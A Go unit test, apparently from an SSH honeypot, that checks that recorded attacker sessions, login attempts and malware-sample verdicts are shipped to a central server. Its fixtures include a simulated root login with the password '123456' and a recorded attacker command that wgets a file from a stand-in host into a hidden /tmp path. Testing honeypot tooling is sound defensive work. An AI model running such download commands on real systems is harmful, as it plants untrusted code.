package ingest

import (
	"compress/gzip"
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"sync"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/store"
)

func TestShipperSyncsSessionsAuthAndVerdicts(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	sess := &store.Session{
		SID:           "sess-1",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		Arch:          "sparc64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "123456",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		RemoteAddr:    "203.0.113.42:54321",
		RemoteIP:      "203.0.113.42",
		LocalAddr:     "10.0.0.1:22",
		StartTime:     now,
		EndTime:       now.Add(4 * time.Second),
		RXBytes:       128,
		TXBytes:       512,
	}
	if err := st.SaveSession(ctx, sess); err != nil {
		t.Fatalf("save session: %v", err)
	}
	if err := st.LinkSessionConnection(ctx, "sess-1", "conn-1"); err != nil {
		t.Fatalf("link conn: %v", err)
	}
	if err := st.AppendEvent(ctx, &store.Event{
		SID:      "sess-1",
		TS:       now.Add(time.Second),
		Kind:     "cmd",
		Input:    "apt-get update",
		Output:   "-bash: apt-get: command not found\n",
		ExitCode: 127,
	}); err != nil {
		t.Fatalf("append event: %v", err)
	}
	if err := st.RecordAuth(ctx, &store.AuthAttempt{
		TS:            now,
		SID:           "conn-1",
		RemoteIP:      "203.0.113.42",
		User:          "root",
		Method:        "password",
		Secret:        "wrongpass",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		Accepted:      false,
	}); err != nil {
		t.Fatalf("record auth 1: %v", err)
	}
	if err := st.RecordAuth(ctx, &store.AuthAttempt{
		TS:            now.Add(time.Second),
		SID:           "conn-1",
		RemoteIP:      "203.0.113.42",
		User:          "root",
		Method:        "password",
		Secret:        "123456",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		Accepted:      true,
	}); err != nil {
		t.Fatalf("record auth 2: %v", err)
	}
	if err := st.RecordSSHRequest(ctx, "conn-1", "pty-req", "term=xterm", []byte{1, 2, 3}, true); err != nil {
		t.Fatalf("record ssh req: %v", err)
	}
	digest, _, err := st.PutBlob(ctx, []byte("this is definitely a fake malware sample payload > 32 bytes"), now)
	if err != nil {
		t.Fatalf("put blob: %v", err)
	}
	if err := st.RecordSampleRef(ctx, &store.SampleRef{
		SHA256:  digest,
		SID:     "sess-1",
		TS:      now.Add(2 * time.Second),
		Op:      "write",
		Path:    "/tmp/.x",
		Command: "wget http://example.invalid/x -O /tmp/.x",
	}); err != nil {
		t.Fatalf("record sample ref: %v", err)
	}

	var (
		mu       sync.Mutex
		sessions []SessionBundle
		batches  []AuthBatch
		verdicts []VerdictUpdate
	)

	handler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if got := r.Header.Get("Authorization"); got != "Bearer secret-tok" {
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		if r.Header.Get("Content-Encoding") != "gzip" {
			http.Error(w, "expected gzip", http.StatusBadRequest)
			return
		}
		gzr, err := gzip.NewReader(r.Body)
		if err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		defer func() {
			if err := gzr.Close(); err != nil {
				t.Errorf("close gzip: %v", err)
			}
		}()

		mu.Lock()
		defer mu.Unlock()
		switch r.URL.Path {
		case "/api/v1/ingest/session":
			var b SessionBundle
			if err := json.NewDecoder(gzr).Decode(&b); err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			sessions = append(sessions, b)
		case "/api/v1/ingest/auth":
			var b AuthBatch
			if err := json.NewDecoder(gzr).Decode(&b); err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			batches = append(batches, b)
		case "/api/v1/ingest/verdict":
			var v VerdictUpdate
			if err := json.NewDecoder(gzr).Decode(&v); err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			verdicts = append(verdicts, v)
		default:
			http.NotFound(w, r)
			return
		}
		w.WriteHeader(http.StatusAccepted)
	})

	client := NewClient("http://master.test", "secret-tok")
	client.HTTP = &http.Client{Transport: handlerTransport{h: handler}}
	client.BaseBackoff = time.Millisecond
	shipper := NewShipper(st, client, "sensor-a", "sparky-t4", "Oracle Solaris 11.2", "sparc64")
	shipper.SendVerdictAsync(digest, `{"status":"analyzed","severity":"hostile"}`)
	shipper.SyncOnce(ctx)
	// Second sync should be a no-op because session + auth cursor are already marked synced.
	shipper.SyncOnce(ctx)

	mu.Lock()
	defer mu.Unlock()
	if len(sessions) != 1 {
		t.Fatalf("expected 1 session upload, got %d", len(sessions))
	}
	got := sessions[0]
	if got.SID != "sess-1" || got.Sensor != "sensor-a" || len(got.Events) != 1 || len(got.AuthAttempts) != 2 || len(got.SSHRequests) != 1 || len(got.Samples) != 1 {
		t.Fatalf("unexpected session bundle: %+v", got)
	}
	if len(batches) != 1 || len(batches[0].Attempts) != 2 {
		t.Fatalf("expected 1 auth batch with 2 attempts, got %+v", batches)
	}
	if len(verdicts) != 1 || verdicts[0].Verdict == "" {
		t.Fatalf("expected 1 verdict update, got %+v", verdicts)
	}
}

type handlerTransport struct {
	h http.Handler
}

func (ht handlerTransport) RoundTrip(req *http.Request) (*http.Response, error) {
	rec := httptest.NewRecorder()
	ht.h.ServeHTTP(rec, req)
	return rec.Result(), nil
}
